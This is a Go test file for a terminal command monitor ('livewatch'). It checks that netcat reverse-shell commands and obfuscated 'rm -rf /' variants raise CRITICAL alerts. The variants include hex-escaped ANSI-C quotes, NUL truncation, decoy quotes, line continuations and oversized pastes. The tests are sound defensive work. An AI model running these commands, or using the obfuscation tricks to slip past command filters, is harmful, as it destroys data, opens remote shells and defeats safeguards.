package livewatch

import (
	"strings"
	"testing"
)

func TestLoop7_P1_1_NetcatTrigger(t *testing.T) {
	cases := []string{
		"netcat -e /bin/sh 10.0.0.1 4444",
		"/bin/netcat --exec /bin/sh 10.0.0.1 4444",
		"/usr/bin/netcat -c /bin/bash 10.0.0.1 4444",
	}
	for _, cmd := range cases {
		a := InspectCommand(cmd)
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_REVERSE_SHELL" {
			t.Fatalf("InspectCommand(%q): expected CRITICAL LIVE_REVERSE_SHELL, got %+v", cmd, a)
		}
	}
	// Benign netcat port check without -e/-c/--exec should not alert.
	if a := InspectCommand("netcat -zv 10.0.0.1 443"); a != nil {
		t.Fatalf("InspectCommand(benign netcat): unexpected alert %+v", a)
	}
}

func TestLoop7_P1_2_ViewBDecoyDollarSingleQuoteAndExpandedNULSep(t *testing.T) {
	// Direct View B unit tests (independent of View A).
	decoyCases := []struct {
		name string
		in   string
		want string
	}{
		{
			name: "decoy_dollar_quote_before_real_ansic",
			in:   "echo \"$'\"; $'\\x72\\x6d' -rf /",
			want: "rm -rf /",
		},
		{
			name: "heredoc_decoy_dollar_quote_before_real_ansic",
			in:   "cat <<EOF\n'\nEOF\necho \"$'\" ; $'\\x72\\x6d' -rf /",
			want: "rm -rf /",
		},
		{
			name: "even_backslashes_before_real_dollar_quote",
			in:   `echo "$'\\$'\x72\x6d' -rf /`,
			want: `rm -rf /`,
		},
		{
			name: "nul_truncation_stops_at_double_quote_space_cmdsubst",
			in:   "echo \"$'\x00\" $(r\\\nm -rf /) # '",
			want: "$(rm -rf /)",
		},
		{
			name: "nul_escape_truncation_stops_at_double_quote_space_cmdsubst",
			in:   "echo \"$'\\x00\" $(r\\\nm -rf /) # '",
			want: "$(rm -rf /)",
		},
		{
			name: "nul_escape_truncation_stops_at_single_ampersand",
			in:   `echo "$'\x00&rm -rf / # '`,
			want: "rm -rf /",
		},
		{
			name: "nul_escape_truncation_stops_at_backtick",
			in:   "echo \"$'\\x00`rm -rf /` # '",
			want: "rm -rf /",
		},
		{
			name: "nul_escape_truncation_stops_at_dollar_single",
			in:   `echo "$'\x00$'\x72\x6d' -rf / # '`,
			want: "rm -rf /",
		},
		{
			name: "nul_escape_truncation_stops_at_cr",
			in:   "echo \"$'\\x00\rrm -rf / # '",
			want: "rm -rf /",
		},
	}
	for _, tc := range decoyCases {
		t.Run("viewB_"+tc.name, func(t *testing.T) {
			got := aggressiveShellDecode(tc.in)
			if !strings.Contains(got, tc.want) {
				t.Fatalf("aggressiveShellDecode(%q) = %q, expected substring %q", tc.in, got, tc.want)
			}
		})
	}

	// Ensure escaped `\$'` inside real $'...' is NOT split prematurely.
	if got := aggressiveShellDecode(`echo $'foo\$' ; ls`); got != `echo foo\$ ; ls` {
		t.Fatalf("aggressiveShellDecode escaped dollar before close quote: got %q", got)
	}

	// Exact P1-2 regression tests.
	cmd := "echo \"`echo \" #\"`\" \"$'\"; $'\\x72\\x6d' -rf /"
	if a := InspectCommand(cmd); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("InspectCommand(%q): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", cmd, a)
	}

	heredocCmd := "cat <<EOF\n'\nEOF\necho \"$'\" ; $'\\x72\\x6d' -rf /"
	if a := InspectScript(heredocCmd); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("InspectScript(heredoc): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	scriptLiteralNUL := "echo \"`echo \" #\"`\" \"$'\x00\" $(r\\\nm -rf /) # '"
	if a := InspectScript(scriptLiteralNUL); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("InspectScript(literal NUL): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	scriptEscapedNUL := "echo \"`echo \" #\"`\" \"$'\\x00\" $(r\\\nm -rf /) # '"
	if a := InspectScript(scriptEscapedNUL); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("InspectScript(escaped \\x00): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}
}

func TestLoop7_P1_3_ViewALexerFixes(t *testing.T) {
	// P1-3a: unescaped `"` inside ctxBacktickDouble / ctxBacktickDoubleQuote.
	t.Run("P1_3a_backtick_double_unescaped_quote", func(t *testing.T) {
		ansic := "echo \"`echo \" #\"`\" ; $'\\x72\\x6d' -rf /"
		if got := unwrapANSICAndLocaleQuotes(ansic); !strings.Contains(got, "rm -rf /") {
			t.Fatalf("View A unwrapANSICAndLocaleQuotes failed on unescaped quote in backtick-double: %q", got)
		}
		cont := "echo \"`echo \" #\"`\" ; r\\\nm -rf /"
		if got := stripPOSIXLineContinuations(cont, false); !strings.Contains(got, "rm -rf /") {
			t.Fatalf("View A stripPOSIXLineContinuations failed on unescaped quote in backtick-double: %q", got)
		}
		if !endsWithActiveLineContinuation([]byte("echo \"`echo \" #\"`\" && r\\")) {
			t.Fatal("endsWithActiveLineContinuation failed on unescaped quote in backtick-double")
		}
		if endsWithActiveLineContinuation([]byte("echo \"`echo \" #\"`\" # \\")) {
			t.Fatal("endsWithActiveLineContinuation should be false in trailing comment after unescaped quote in backtick-double")
		}
		if a := InspectCommand(ansic); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("InspectCommand(%q): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", ansic, a)
		}
		if a := InspectScript(cont); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("InspectScript(%q): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", cont, a)
		}
	})

	// P1-3b: `$$` PID expansion consumed together (and across line continuation) without triggering `$'...'`.
	t.Run("P1_3b_double_dollar_outside_double_quotes", func(t *testing.T) {
		cmd := `echo $$'\' "'" ; echo "$'" ; $'\x72\x6d' -rf /`
		if got := unwrapANSICAndLocaleQuotes(cmd); !strings.Contains(got, "rm -rf /") {
			t.Fatalf("View A unwrapANSICAndLocaleQuotes failed on $$'\\': %q", got)
		}
		cont := "echo $$'\\' \"'\" ; r\\\nm -rf /"
		if got := stripPOSIXLineContinuations(cont, false); !strings.Contains(got, "rm -rf /") {
			t.Fatalf("View A stripPOSIXLineContinuations failed on $$'\\': %q", got)
		}
		splitCont := "echo $\\\n$'\\' \"'\" ; r\\\nm -rf /"
		if got := stripPOSIXLineContinuations(splitCont, false); !strings.Contains(got, "rm -rf /") {
			t.Fatalf("View A stripPOSIXLineContinuations failed on split $\\\\\\n$'\\': %q", got)
		}
		if !endsWithActiveLineContinuation([]byte(`echo $$'\' "'" && r\`)) {
			t.Fatal("endsWithActiveLineContinuation failed on $$'\\'")
		}
		// Three dollars `$$$'\x72\x6d'` = PID `$$` + ANSI-C `$'\x72\x6d'`.
		triple := `echo $$$'\x72\x6d' && $'\x72\x6d' -rf /`
		if got := unwrapANSICAndLocaleQuotes(triple); !strings.Contains(got, "echo $$rm") {
			t.Fatalf("View A unwrapANSICAndLocaleQuotes failed on $$$'...': %q", got)
		}
		if a := InspectCommand(cmd); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("InspectCommand(%q): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", cmd, a)
		}
		if a := InspectScript(splitCont); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("InspectScript(%q): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", splitCont, a)
		}
	})

	// P1-3c: `$(case x in (a) esac)` pattern parens restoring atCmdStart=true in ctxCase.
	t.Run("P1_3c_case_optional_open_paren_esac", func(t *testing.T) {
		cmd := `echo "$(case x in (a) esac) #" ; $'\x72\x6d' -rf /`
		if got := unwrapANSICAndLocaleQuotes(cmd); !strings.Contains(got, "rm -rf /") {
			t.Fatalf("View A unwrapANSICAndLocaleQuotes failed on $(case x in (a) esac): %q", got)
		}
		cont := "echo \"$(case x in (a) esac) #\" ; r\\\nm -rf /"
		if got := stripPOSIXLineContinuations(cont, false); !strings.Contains(got, "rm -rf /") {
			t.Fatalf("View A stripPOSIXLineContinuations failed on $(case x in (a) esac): %q", got)
		}
		if !endsWithActiveLineContinuation([]byte(`echo "$(case x in (a) esac) #" && r\`)) {
			t.Fatal("endsWithActiveLineContinuation failed on $(case x in (a) esac)")
		}
		if a := InspectCommand(cmd); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("InspectCommand(%q): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", cmd, a)
		}
		if a := InspectScript(cont); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("InspectScript(%q): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", cont, a)
		}
	})
}

func TestLoop7_P1_4_IncrementalMultiLineQuoteStatePast16KiB(t *testing.T) {
	payload := "echo '" + strings.Repeat("a", 16000) + "\n" + strings.Repeat("b", 500) + "'; echo \"\n$(r\\\nm -rf /)\"\n"

	t.Run("FeedPasteDelta", func(t *testing.T) {
		w := &LineWatcher{}
		a := w.FeedPasteDelta([]byte(payload))
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta(>16KiB multi-line quote): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})

	t.Run("FeedNonPTYBytes", func(t *testing.T) {
		w := &LineWatcher{}
		a := w.FeedNonPTYBytes([]byte(payload))
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedNonPTYBytes(>16KiB multi-line quote): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})

	t.Run("FeedKeysymEvent", func(t *testing.T) {
		w := &LineWatcher{}
		var best *Alert
		for i := 0; i < len(payload); i++ {
			b := payload[i]
			ks := int(b)
			if b == '\n' {
				ks = 0xFF0D
			}
			best = betterAlert(best, w.FeedKeysymEvent(ks, true))
		}
		if best == nil || best.Severity != "CRITICAL" || best.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedKeysymEvent(>16KiB multi-line quote): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", best)
		}
	})

	t.Run("FeedPasteBytes", func(t *testing.T) {
		w := &LineWatcher{}
		a := w.FeedPasteBytes([]byte(payload))
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteBytes(>16KiB multi-line quote): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})

	t.Run("SingleLineEvictionPreservesQuoteState", func(t *testing.T) {
		longPayload := "echo '" + strings.Repeat("a", 20000) + "\n" + strings.Repeat("b", 500) + "'; echo \"\n$(r\\\nm -rf /)\"\n"
		w := &LineWatcher{}
		a := w.FeedNonPTYBytes([]byte(longPayload))
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedNonPTYBytes(>20KiB single-line eviction): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})

	t.Run("CtrlCClearsIncrementalQuoteState", func(t *testing.T) {
		w := &LineWatcher{}
		// Open a single quote, then cancel with Ctrl+C, then send line-continued command.
		_ = w.FeedPasteDelta([]byte("echo 'unclosed\n"))
		_ = w.FeedPasteDelta([]byte{0x03})
		a := w.FeedPasteDelta([]byte("r\\\nm -rf /\n"))
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta(after Ctrl+C): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})

	t.Run("MultiLineUnclosedANSICQuoteState", func(t *testing.T) {
		ansicPayload := "echo $'" + strings.Repeat("a", 16000) + "\n" + strings.Repeat("b", 500) + "\\'still_in'; echo \"\n$(r\\\nm -rf /)\"\n"
		w := &LineWatcher{}
		a := w.FeedPasteDelta([]byte(ansicPayload))
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta(multi-line $'...'): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})
}
